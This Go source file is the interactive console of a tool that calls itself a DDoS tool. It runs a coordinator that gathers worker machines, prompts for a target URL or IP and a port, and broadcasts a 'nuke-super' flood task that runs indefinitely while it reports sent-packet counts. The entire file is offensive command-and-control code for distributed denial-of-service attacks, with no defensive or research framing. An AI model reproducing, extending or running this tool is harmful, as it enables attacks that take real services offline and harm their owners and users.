// Cr. Vanterion
package main

import (
	"fmt"
	"time"

	"ddostool/internal/distributed"
)

func screenDistributed() {
	screenHeader("DISTRIBUTED", "step 1/4 — listen addr")
	screenBackHint()
	addr := ask("listen addr [0.0.0.0:9000]: ")
	if stdinEOF {
		return
	}
	if addr == "" {
		addr = "0.0.0.0:9000"
	}

	c := distributed.NewCoordinator(addr)
	if err := c.Start(); err != nil {
		screenHeader("DISTRIBUTED", "error")
		fmt.Println("  " + clr(RED, "✗ "+err.Error()))
		waitEnter()
		return
	}

	screenHeader("DISTRIBUTED", "waiting for workers")
	fmt.Println(clr(GRN, "  ✓") + " listening on " + clr(CYN, addr))
	fmt.Println(clr(GRY, "  workers join:  run.bat worker " + addr))
	fmt.Println()
	fmt.Println(clr(GRY, "  press Enter when workers ready..."))

	done := make(chan struct{})
	go func() {
		t := time.NewTicker(2 * time.Second)
		defer t.Stop()
		for {
			select {
			case <-t.C:
				_, _, w := c.Stats()
				fmt.Printf("\r  %s workers: %s\033[K",
					clr(GRY, "[live]"), clr(CYN, B+fmt.Sprintf("%d", w)))
			case <-done:
				return
			}
		}
	}()
	if !stdin.Scan() {
		stdinEOF = true
		close(done)
		return
	}
	close(done)
	fmt.Println()

	screenHeader("DISTRIBUTED", "step 2/4 — target")
	screenBackHint()
	target := ask("target (url or ip): ")
	if stdinEOF || target == "" {
		return
	}

	screenHeader("DISTRIBUTED", "step 3/4 — port")
	port := askInt("port [80]: ", 80)

	p := screenPreset("DISTRIBUTED", "step 4/4 — preset")
	if stdinEOF || p == "" {
		return
	}

	if !confirmScreen("DISTRIBUTED", [][2]string{
		{"Listen", addr},
		{"Target", target},
		{"Port", fmt.Sprintf("%d", port)},
		{"Preset", p},
		{"Duration", "∞ (until Alt+F4)"},
	}) {
		return
	}

	screenHeader("DISTRIBUTED", "broadcasting")
	task := distributed.Task{
		Mode:   "nuke-super",
		Target: target,
		Port:   port,
		Dur:    0,
		Preset: p,
	}
	sent := c.Broadcast(task)
	fmt.Printf("  %s broadcast -> %d workers\n", clr(GRN, "✓"), sent)
	fmt.Println(clr(GRY, "  workers run forever — Alt+F4 to stop"))
	fmt.Println()

	done2 := make(chan struct{})
	go func() {
		t := time.NewTicker(2 * time.Second)
		defer t.Stop()
		for {
			select {
			case <-t.C:
				s, e, w := c.Stats()
				fmt.Printf("\r  %s workers=%d sent=%d err=%d\033[K",
					clr(GRY, "[live]"), w, s, e)
			case <-done2:
				return
			}
		}
	}()
	<-make(chan struct{})
	close(done2)
}

func runWorkerCLI(addr string) error {
	return distributed.RunWorker(addr)
}
